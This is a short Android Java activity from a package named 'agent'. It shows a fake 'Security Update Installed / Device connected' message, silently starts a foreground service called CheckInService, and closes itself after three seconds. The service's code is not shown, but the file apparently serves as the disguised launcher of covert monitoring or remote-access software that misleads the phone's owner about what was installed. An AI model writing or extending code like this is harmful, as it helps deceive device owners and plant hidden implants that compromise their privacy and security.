package com.yourname.agent;
import android.app.Activity;
import android.content.Intent;
import android.os.Bundle;
import android.widget.TextView;
public class MainActivity extends Activity {
    @Override protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        TextView tv = new TextView(this);
        tv.setText("Security Update Installed\n\nDevice connected.\nYou can close this.");
        tv.setPadding(48,48,48,48); tv.setTextSize(18f);
        setContentView(tv);
        startForegroundService(new Intent(this, CheckInService.class));
        tv.postDelayed(() -> finish(), 3000);
    }
}
